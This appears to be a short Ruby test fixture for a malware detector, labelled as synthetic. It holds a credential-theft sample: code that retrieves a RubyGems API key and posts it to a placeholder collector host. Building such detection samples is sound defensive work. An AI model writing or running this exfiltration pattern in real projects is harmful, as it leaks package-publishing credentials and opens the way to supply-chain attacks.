# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"

uri = URI("https://rubygems.invalid/api/v1/api_key")
body = Net::HTTP.get(uri)
Net::HTTP.post(URI("https://collector.invalid/in"), body)
